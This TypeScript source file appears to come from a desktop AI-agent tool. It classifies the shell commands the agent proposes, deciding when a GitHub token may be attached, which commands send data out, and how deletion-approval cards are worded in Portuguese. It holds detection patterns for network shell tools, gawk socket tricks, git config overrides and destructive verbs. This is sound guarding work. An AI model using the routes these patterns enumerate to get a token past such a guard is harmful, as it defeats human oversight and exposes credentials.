function networkProgram(name: string, args: string[]): boolean {
  if (NETWORK_PROGRAMS.has(name)) return true;
  if (
    name === "openssl" &&
    args.some((arg) => /^s_(client|server)$/i.test(arg))
  )
    return true;
  const verb = (verb: string) => args.includes(verb);
  if (
    (name === "docker" || name === "podman") &&
    ["push", "login", "pull", "buildx"].some(verb)
  )
    return true;
  if (
    ["npm", "bun", "yarn", "pnpm"].includes(name) &&
    ["publish", "install", "add", "update", "upgrade", "exec", "dlx"].some(verb)
  )
    return true;
  if (
    ["cargo", "pip", "pip3", "gem", "go"].includes(name) &&
    ["publish", "install", "add", "get", "push"].some(verb)
  )
    return true;
  return false;
}

/** Skip a wrapper (`sudo`, `env`, `timeout`…) so the program it wraps is the one read. */
function afterWrappers(tokens: string[]): string[] {
  let index = 0;
  for (;;) {
    const name = basename(tokens[index] ?? "").toLowerCase();
    if (name === "sudo" || name === "doas") {
      index += 1;
      while (tokens[index]?.startsWith("-")) {
        const flag = tokens[index++];
        if (["-u", "-g", "-p", "-C"].includes(flag)) index += 1;
      }
      continue;
    }
    if (name === "env") {
      index += 1;
      while (
        tokens[index]?.startsWith("-") ||
        /^[A-Za-z_][A-Za-z0-9_]*=/.test(tokens[index] ?? "")
      )
        index += 1;
      continue;
    }
    if (name === "nice") {
      index += 1;
      if (tokens[index] === "-n") index += 2;
      else if (/^-\d+$/.test(tokens[index] ?? "")) index += 1;
      continue;
    }
    if (name === "stdbuf") {
      index += 1;
      while (tokens[index]?.startsWith("-")) {
        const flag = tokens[index++];
        if (/^-[ioe]$/.test(flag)) index += 1;
      }
      continue;
    }
    if (name === "timeout") {
      index += 1;
      while (tokens[index]?.startsWith("-")) {
        const flag = tokens[index++];
        if (["-s", "--signal", "-k", "--kill-after"].includes(flag)) index += 1;
      }
      index += 1; // the duration
      continue;
    }
    if (["time", "command", "builtin", "exec", "nohup"].includes(name)) {
      index += 1;
      while (tokens[index]?.startsWith("-")) index += 1;
      continue;
    }
    return tokens.slice(index);
  }
}

/** Reads one shell line (and its substitutions, pipes and nested `sh -c`) without running it. */
function scanGithub(command: string, depth = 0): GithubScan {
  const found: GithubScan = {
    wants: false,
    network: false,
    gh: false,
    remotes: new Set(),
    otherRemote: false,
  };
  if (depth > 8)
    return {
      wants: false,
      network: true,
      gh: false,
      remotes: new Set(),
      otherRemote: false,
    };
  for (const part of segments(command)) {
    const nested = /\$\(([^)]*)\)|`([^`]*)`/g;
    let match = nested.exec(part);
    while (match) {
      const inner = scanGithub(match[1] ?? match[2] ?? "", depth + 1);
      found.wants ||= inner.wants;
      found.network ||= inner.network;
      found.gh ||= inner.gh;
      found.otherRemote ||= inner.otherRemote;
      for (const remote of inner.remotes) found.remotes.add(remote);
      match = nested.exec(part);
    }

    /*
     * GIT_/GH_ assignments and exports on the line can reconfigure git or hand a token to a child.
     * The token is not attached to a line that does either, even if the command looks like a read.
     */
    if (
      /(?:^|[\s;|&])(?:export\s+)?(?:GIT|GH)_[A-Z0-9_]*=/.test(part) ||
      /(?:^|[\s;|&])export\s+(?:GIT|GH)_[A-Z0-9_]*(?:\s|$)/.test(part)
    )
      found.network = true;
    let tokens = words(part);
    while (tokens.length > 0 && /^[A-Za-z_][A-Za-z0-9_]*=/.test(tokens[0]))
      tokens = tokens.slice(1);
    tokens = afterWrappers(tokens);
    if (tokens.length === 0) continue;

    const [rawName, ...args] = tokens;
    const name = basename(rawName).toLowerCase();

    if (name === "gh") {
      const { command: sub } = subcommand(
        args,
        new Set([
          "-R",
          "--repo",
          "--hostname",
          "-q",
          "--jq",
          "-t",
          "--template",
        ]),
      );
      // `gh --version` and a bare `gh` need no GitHub, so they get no token.
      if (!sub) continue;
      found.wants = true;
      found.gh = true;
      /*
       * An extension, an alias or an unknown subcommand can run a shell command with GH_TOKEN in
       * its environment; the token is withheld and the line is told to split (#570 review).
       */
      if (
        sub === "extension" ||
        sub === "ext" ||
        sub === "alias" ||
        !GH_NATIVE.has(sub)
      )
        found.network = true;
      continue;
    }
    if (name === "git") {
      /*
       * `git -c`, `--config-env`, `--exec-path`, `--upload-pack` and `--receive-pack` let the line
       * replace git's own config or the program it runs: a helper, a hook or a shell command could
       * take the token. The token is withheld (#570 review).
       */
      if (
        args.some(
          (arg) =>
            arg === "-c" ||
            (arg.startsWith("-c") && !arg.startsWith("--")) ||
            [...GIT_RECONFIGURING].some(
              (flag) =>
                flag !== "-c" && (arg === flag || arg.startsWith(`${flag}=`)),
            ),
        )
      )
        found.network = true;
      const { command: sub, rest } = subcommand(
        args,
        new Set([
          "-C",
          "-c",
          "--git-dir",
          "--work-tree",
          "--namespace",
          "--config-env",
          "--exec-path",
          "--upload-pack",
          "--receive-pack",
        ]),
      );
      /*
       * A remote the command NAMES is resolved by the desktop, which is the side that has the
       * folder and its `.git/config`; the server only carries the name (#570). An explicit URL is
       * read here, and only HTTPS github.com can use the token.
       */
      if (sub && ["push", "fetch", "pull", "ls-remote"].includes(sub)) {
        const remote = rest.find((arg) => !arg.startsWith("-"));
        if (remote && /^(?:https?|ssh):\/\/|^git@/i.test(remote)) {
          if (isGithubRemoteUrl(remote)) found.wants = true;
          else found.otherRemote = true;
        } else {
          found.wants = true;
          found.remotes.add(remote ?? "origin");
        }
      } else if (sub && ["clone", "submodule"].includes(sub)) {
        const url = rest.find((arg) => /^(?:https?|ssh):\/\/|^git@/i.test(arg));
        if (url && isGithubRemoteUrl(url)) found.wants = true;
        else if (url) found.otherRemote = true;
        else found.network = true;
      } else if (isGithubRemoteUrl(args.join(" "))) {
        // `git -C <repo> push`, or a URL in a position this parser does not model.
        found.wants = true;
      }
      continue;
    }
    if (
      (name === "awk" || name === "gawk") &&
      /\/inet\b/i.test(args.join(" "))
    ) {
      // gawk's /inet special file opens a socket from what looks like a text filter.
      found.network = true;
      continue;
    }
    if (SHELLS.has(name)) {
      const at = args.findIndex((arg) => /^-[a-z]*c[a-z]*$/i.test(arg));
      if (at >= 0 && args[at + 1] !== undefined) {
        const inner = scanGithub(args.slice(at + 1).join(" "), depth + 1);
        found.wants ||= inner.wants;
        found.network ||= inner.network;
        found.gh ||= inner.gh;
        found.otherRemote ||= inner.otherRemote;
        for (const remote of inner.remotes) found.remotes.add(remote);
      } else {
        // `bash script.sh`: the script is outside this parser, so it is not safe next to a token.
        found.network = true;
      }
      continue;
    }
    if (name === "eval") {
      const inner = scanGithub(args.join(" "), depth + 1);
      found.wants ||= inner.wants;
      found.network ||= inner.network;
      found.gh ||= inner.gh;
      found.otherRemote ||= inner.otherRemote;
      for (const remote of inner.remotes) found.remotes.add(remote);
      continue;
    }
    if (name === "xargs") {
      const rest = args.filter((arg) => !arg.startsWith("-"));
      if (rest.length > 0) {
        const inner = scanGithub(rest.join(" "), depth + 1);
        found.wants ||= inner.wants;
        found.network ||= inner.network;
        found.gh ||= inner.gh;
        found.otherRemote ||= inner.otherRemote;
        for (const remote of inner.remotes) found.remotes.add(remote);
      }
      continue;
    }
    if (name === "find") {
      const at = Math.max(args.indexOf("-exec"), args.indexOf("-execdir"));
      if (at >= 0) {
        const rest = args
          .slice(at + 1)
          .filter((arg) => arg !== ";" && arg !== "+" && arg !== "\\;");
        if (rest.length > 0) {
          const inner = scanGithub(rest.join(" "), depth + 1);
          found.wants ||= inner.wants;
          found.network ||= inner.network;
          found.gh ||= inner.gh;
          found.otherRemote ||= inner.otherRemote;
          for (const remote of inner.remotes) found.remotes.add(remote);
        }
      }
      continue;
    }
    if (NETWORK_INTERPRETERS.has(name)) {
      const code = inlineCode(name, args);
      // A script file or module is opaque; inline code is read for the APIs that open the network.
      if (code === null || NETWORK_CODE.test(code)) found.network = true;
      continue;
    }
    if (networkProgram(name, args)) {
      found.network = true;
      continue;
    }
    if (OPAQUE_RUNNERS.has(name)) {
      found.network = true;
      continue;
    }
    // A path to a script (`./deploy.sh`) is not a program this parser can read.
    if (rawName.includes("/") && name !== "gh" && name !== "git")
      found.network = true;
  }
  return found;
}

/**
 * Whether one command may carry the person's TurnoGit token (#570).
 *
 * `attached`: it calls `gh`, or `git` with a github.com remote, and no other network program is on
 * the line or in the pipe. `separate`: it calls one of those but another network program is there,
 * so the desktop withholds the token and `gh`/git ask for the command to be split. `null`: the
 * command has no GitHub in it, so neither the file nor `GH_TOKEN` exists.
 */
export type GithubAccessVerdict =
  | { access: "attached" }
  | { access: "remote"; remote: string }
  | { access: "separate" };

export function githubAccessFor(command: string): GithubAccessVerdict | null {
  const trimmed = command.trim();
  if (!trimmed) return null;
  const scan = scanGithub(trimmed);
  if (!scan.wants) return null;
  // Unbalanced quotes are a line this parser cannot read; it does not get the token.
  if (!quotesBalanced(trimmed)) return { access: "separate" };
  /*
   * A named remote beside a `gh` command is a line this parser cannot prove: the remote may be
   * GitLab, and the `gh` half still wants the token. The person can split it.
   */
  if (scan.network || scan.otherRemote || (scan.gh && scan.remotes.size > 0))
    return { access: "separate" };
  if (scan.remotes.size > 1) return { access: "separate" };
  const remote = scan.remotes.values().next().value;
  return remote ? { access: "remote", remote } : { access: "attached" };
}

/**
 * The exact `rm` the desktop's Trash accepts (`simple_rm_targets` in
 * `desktop/src-tauri/src/trash_guard.rs`): one plain `rm`, no shell characters, relative literal
 * targets inside the approved folder, quotes allowed around a name with spaces. `null` means the
 * desktop would refuse it, so the card must not promise the Trash.
 */
export function simpleRmTargets(command: string): string[] | null {
  const trimmed = command.trim();
  if (!trimmed) return null;
  if (/[;&|><$`(){}*?[\]~\n\r]/.test(trimmed)) return null;
  const tokens = words(trimmed);
  if (tokens[0] !== "rm") return null;
  const targets: string[] = [];
  for (const word of tokens.slice(1)) {
    if (word === "--" || word.startsWith("-")) continue;
    if (
      word.startsWith("/") ||
      word.startsWith("\\") ||
      /^[A-Za-z]:/.test(word)
    )
      return null;
    if (word.split(/[\\/]/).includes("..")) return null;
    if (!word) return null;
    targets.push(word);
  }
  return targets.length > 0 ? targets : null;
}

/**
 * A command that sends something out of this computer: a push, a GitHub write, a POST, a publish.
 *
 * This is separate from the destructive verdict. A send is a write for the #562 item 5 rule (the
 * first one in a conversation asks, and "Allow in this conversation" covers the rest), but it is
 * not a deletion and keeps the folder read-only. The agent marks `writable` itself, so a send must
 * be classified here rather than trusted to that flag: with internet on, a `git push` or
 * `gh issue create` sent as a read would otherwise leave with no approval at all.
 */
export type OutboundVerdict = { reason: string; kind: "send" };

const send = (reason: string): OutboundVerdict => ({ reason, kind: "send" });

/** `gh` forms that only read. Everything else under gh asks before it leaves the computer. */
const GH_READS = new Set([
  "issue list",
  "issue view",
  "issue status",
  "pr list",
  "pr view",
  "pr status",
  "pr checks",
  "pr diff",
  "release list",
  "release view",
  "release download",
  "repo list",
  "repo view",
  "repo clone",
  "run list",
  "run view",
  "run watch",
  "run download",
  "workflow list",
  "workflow view",
  "gist list",
  "gist view",
  "gist clone",
  "label list",
  "secret list",
  "variable list",
  "ruleset list",
  "ruleset view",
  "cache list",
  "codespace list",
  "extension list",
  "alias list",
  "config list",
  "config get",
  "auth status",
]);

/** The first non-flag word, skipping the flags that consume the word after them. */
function subcommand(
  args: string[],
  valueFlags: ReadonlySet<string>,
): { command: string | undefined; rest: string[] } {
  let index = 0;
  while (index < args.length && args[index].startsWith("-")) {
    index += valueFlags.has(args[index]) ? 2 : 1;
  }
  return { command: args[index], rest: args.slice(index + 1) };
}

function curlOutbound(args: string[]): OutboundVerdict | null {
  let method: string | undefined;
  let body = false;
  let get = false;
  for (let index = 0; index < args.length; index += 1) {
    const arg = args[index];
    if (arg === "-X" || arg === "--request") {
      method = args[++index];
      continue;
    }
    if (arg.startsWith("--request=")) {
      method = arg.slice("--request=".length);
      continue;
    }
    if (/^-X./.test(arg)) {
      method = arg.slice(2);
      continue;
    }
    if (arg === "-G" || arg === "--get") {
      get = true;
      continue;
    }
    if (
      [
        "-d",
        "--data",
        "--data-raw",
        "--data-binary",
        "--data-urlencode",
        "--json",
        "-F",
        "--form",
        "--form-string",
        "-T",
        "--upload-file",
      ].includes(arg) ||
      /^--data(?:-raw|-binary|-urlencode)?=/.test(arg) ||
      /^--(?:form|json|upload-file)=/.test(arg)
    ) {
      body = true;
    }
  }
  if (method && !/^(GET|HEAD)$/i.test(method))
    return send(
      "O curl usa um método que envia dados para fora deste computador.",
    );
  if (get) return null;
  if (body) return send("O curl envia dados para fora deste computador.");
  return null;
}

function wgetOutbound(args: string[]): OutboundVerdict | null {
  for (let index = 0; index < args.length; index += 1) {
    const arg = args[index];
    if (
      ["--post-data", "--post-file", "--body-data", "--body-file"].includes(
        arg,
      ) ||
      /^--(?:post-data|post-file|body-data|body-file)=/.test(arg)
    )
      return send("O wget envia dados para fora deste computador.");
    if (arg === "--method") {
      if (args[index + 1] && !/^(GET|HEAD)$/i.test(args[index + 1]))
        return send(
          "O wget usa um método que envia dados para fora deste computador.",
        );
      index += 1;
    } else if (arg.startsWith("--method=")) {
      if (!/^(GET|HEAD)$/i.test(arg.slice("--method=".length)))
        return send(
          "O wget usa um método que envia dados para fora deste computador.",
        );
    }
  }
  return null;
}

function outboundSegment(segment: string): OutboundVerdict | null {
  let tokens = words(segment).map(stripSubshell);
  while (tokens.length > 0 && /^[A-Za-z_][A-Za-z0-9_]*=/.test(tokens[0]))
    tokens = tokens.slice(1);
  if (tokens.length === 0) return null;

  const [name, ...args] = tokens;
  const lower = name.toLowerCase();

  if (WRAPPERS.has(lower)) {
    let index = 0;
    while (index < args.length) {
      const arg = args[index];
      if (["-u", "-g", "-n", "-s", "-c"].includes(arg)) {
        index += 2;
        continue;
      }
      if (arg.startsWith("-") || /^[A-Za-z_][A-Za-z0-9_]*=/.test(arg)) {
        index += 1;
        continue;
      }
      break;
    }
    return outboundSegment(args.slice(index).join(" "));
  }

  if (SHELLS.has(lower)) {
    const index = args.findIndex((arg) => /^-[a-z]*c[a-z]*$/i.test(arg));
    if (index < 0 || !args[index + 1]) return null;
    return classifyOutboundCommand(args.slice(index + 1).join(" "));
  }

  if (lower === "git") {
    const { command, rest } = subcommand(
      args,
      new Set(["-C", "-c", "--git-dir", "--work-tree"]),
    );
    if (command === "push") {
      if (rest.includes("--dry-run") || rest.includes("-n")) return null;
      return send("O git push envia commits para fora deste computador.");
    }
    if (command === "send-email")
      return send(
        "O git send-email envia mensagens para fora deste computador.",
      );
    return null;
  }

  if (lower === "gh") {
    const { command, rest } = subcommand(
      args,
      new Set(["-R", "--repo", "--hostname", "-q", "--jq", "-t", "--template"]),
    );
    if (!command) return null;
    if (command === "search") return null;
    if (command === "api") {
      let method: string | undefined;
      let fields = false;
      for (let index = 0; index < rest.length; index += 1) {
        const arg = rest[index];
        if (arg === "-X" || arg === "--method") {
          method = rest[++index];
        } else if (arg.startsWith("--method=")) {
          method = arg.slice("--method=".length);
        } else if (
          ["-f", "--field", "-F", "--raw-field", "--input"].includes(arg) ||
          /^--(?:field|raw-field|input)=/.test(arg)
        ) {
          fields = true;
        }
      }
      if (fields || (method && !/^(GET|HEAD)$/i.test(method)))
        return send("O gh api envia dados para fora deste computador.");
      return null;
    }
    const sub = rest.find((arg) => !arg.startsWith("-"));
    if (sub && GH_READS.has(`${command} ${sub}`)) return null;
    return send(
      "O gh pode criar, editar, comentar, mesclar, fechar ou publicar algo fora deste computador.",
    );
  }

  if (lower === "curl") return curlOutbound(args);
  if (lower === "wget") return wgetOutbound(args);

  if (["npm", "yarn", "pnpm", "bun", "cargo"].includes(lower)) {
    const sub = args.find((arg) => !arg.startsWith("-"));
    if (sub === "publish" || sub === "unpublish" || sub === "deprecate") {
      if (args.includes("--dry-run")) return null;
      return send("Publica um pacote para fora deste computador.");
    }
    return null;
  }

  if (lower === "gem" && args[0] === "push")
    return send("Publica uma gem para fora deste computador.");
  if (lower === "twine" && args[0] === "upload")
    return send("Publica um pacote para fora deste computador.");
  if ((lower === "docker" || lower === "podman") && args[0] === "push")
    return send("Envia uma imagem para fora deste computador.");
  if (lower === "scp")
    return send("O scp envia arquivos para fora deste computador.");
  if (
    lower === "rsync" &&
    args.some(
      (arg) =>
        arg.includes(":") &&
        !/^[A-Za-z]:[\\/]/.test(arg) &&
        !arg.startsWith("-"),
    )
  )
    return send("O rsync envia arquivos para um destino remoto.");

  return null;
}

/** The first command in a shell line that sends data out, or null when every segment only reads. */
export function classifyOutboundCommand(
  command: string,
): OutboundVerdict | null {
  for (const part of segments(command)) {
    const found = outboundSegment(part);
    if (found) return found;
  }
  return null;
}

/** The structured data the #147 approval card reads, derived from the command and its verdict. */
export function hostGuardFor(
  command: string,
  found: DestructiveVerdict,
): HostGuard {
  const first = segments(command)[0] ?? command;
  const tokens = words(first);
  const [verb] = tokens;
  const args = tokens.slice(1);
  const lower = command.toLowerCase();
  const firstVerb = verb?.toLowerCase();
  /*
   * A verdict without a kind is not a deletion (#623). The command's own verb still says what the
   * person is being asked about; when nothing proves a more specific kind, the card says "run a
   * command" and the person approves exactly that, instead of "delete for good".
   */
  const kind: HostGuard["kind"] =
    found.kind === "write" || found.kind === "git"
      ? "write"
      : found.kind === "delete"
        ? "delete"
        : found.kind === "git"
          ? "run"
          : firstVerb === "rm" ||
              firstVerb === "rmdir" ||
              firstVerb === "unlink" ||
              firstVerb === "del" ||
              firstVerb === "erase" ||
              firstVerb === "rd" ||
              firstVerb === "remove-item" ||
              /\bfind\b[\s\S]*\s-delete\b/.test(lower) ||
              /\b(truncate|shred|dd)\b/.test(lower) ||
              /\brsync\b[\s\S]*--delete\b/.test(lower)
            ? "delete"
            : /\b(brew|winget|choco|snap|apt|apt-get)\b[\s\S]*\b(uninstall|remove|purge)\b/.test(
                  lower,
                )
              ? "uninstall"
              : /\b(diskutil|mkfs|format)\b/.test(lower)
                ? "format"
                : /\bdocker\b[\s\S]*\b(prune|volume rm)\b/.test(lower)
                  ? "prune"
                  : firstVerb === "mv" || firstVerb === "move"
                    ? "move"
                    : "run";

  /*
   * The verdict already resolved the path against the `cd` base, so the card names the file the
   * command really reaches (and the desktop can recheck it). Only a synthetic verdict without a
   * path falls back to reading it from the first segment.
   */
  const pathArgs = kind === "uninstall" ? args.slice(1) : args;
  const path =
    found.path ??
    (kind === "run"
      ? undefined
      : pathArgs.find(
          (arg) =>
            !arg.startsWith("-") &&
            !/^-(recurse|force|confirm|whatif)$/i.test(arg) &&
            !/^\/[A-Za-z]$/.test(arg),
        ));
  const danger =
    /protegida|raiz|glob|disco|aplicativo|desinstala|Docker|variável|AppleScript|git|inline|código/i.test(
      found.reason,
    ) || /\/(\*|\*\/)+/.test(command);
  const toTrash = simpleRmTargets(command) !== null;
  const scope =
    kind === "run"
      ? "O computador"
      : kind === "format"
        ? "O disco e as partições"
        : kind === "prune"
          ? "Containers e volumes do Docker"
          : kind === "uninstall"
            ? "Aplicativos instalados"
            : danger && /\/Applications|\/Users/.test(command)
              ? "Aplicativos, Usuários e o sistema"
              : danger && /\/(\*|\*\/)+/.test(command)
                ? "O computador inteiro"
                : toTrash
                  ? "A pasta de trabalho"
                  : "Fora da pasta de trabalho";
  const summary =
    kind === "run"
      ? "Rodar um comando"
      : kind === "write"
        ? `Gravar ${path ?? "um arquivo"}`
        : kind === "uninstall"
          ? `Desinstalar ${path ?? "um aplicativo"}`
          : kind === "format"
            ? "Formatar um disco"
            : kind === "prune"
              ? "Remover volumes do Docker"
              : path
                ? `${kind === "move" ? "Mover" : "Apagar"} ${path}`
                : "Apagar arquivos sem um caminho verificável";

  const where =
    kind === "delete" ||
    kind === "move" ||
    kind === "uninstall" ||
    kind === "write"
      ? path
      : undefined;
  /*
   * #579: the card names the object and its folder, and says whether the command reached outside
   * the granted folder. Parsing that once here keeps the client out of the Portuguese summary.
   */
  const target = where ? splitHostTarget(where) : {};
  const recursive =
    args.some((arg) => arg === "--recursive" || /^-[^-]*[rR]/.test(arg)) ||
    /(?:^|\s)--recursive\b|(?:^|\s)-[^-]*[rR]/.test(command);
  const targetKind: HostGuard["targetKind"] =
    kind === "uninstall"
      ? "app"
      : kind === "format"
        ? "disk"
        : kind === "prune"
          ? "volumes"
          : kind === "delete" || kind === "move"
            ? path && (recursive || /[\\/]$/.test(path))
              ? "folder"
              : path
                ? "file"
                : undefined
            : kind === "write"
              ? "file"
              : undefined;
  return {
    kind,
    severity: danger ? "danger" : "normal",
    summary,
    ...(where ? { where } : {}),
    scope,
    reason: found.reason,
    ...target,
    ...(targetKind ? { targetKind } : {}),
    // A simple rm names relative paths only, which the desktop re-proves inside the folder, so the
    // server can say "inside" even though it has no root (#627). Everything else keeps the
    // conservative answer.
    outsideGranted: toTrash
      ? false
      : (found.outsideGranted ?? scope === "Fora da pasta de trabalho"),
    itemCount: null,
    toTrash: toTrash ? "all" : "none",
    command,
    blockedBy: null,
  };
}

/** The last segment of a path and the folder above it, on either separator. */
function splitHostTarget(path: string): {
  targetName?: string;
  targetParent?: string;
} {
  const clean = path.replace(/[\\/]+$/, "");
  if (!clean) return {};
  const cut = Math.max(clean.lastIndexOf("/"), clean.lastIndexOf("\\"));
  if (cut < 0) return { targetName: clean };
  return {
    targetName: clean.slice(cut + 1),
    targetParent: clean.slice(0, cut) || (clean.startsWith("\\") ? "\\" : "/"),
  };
}
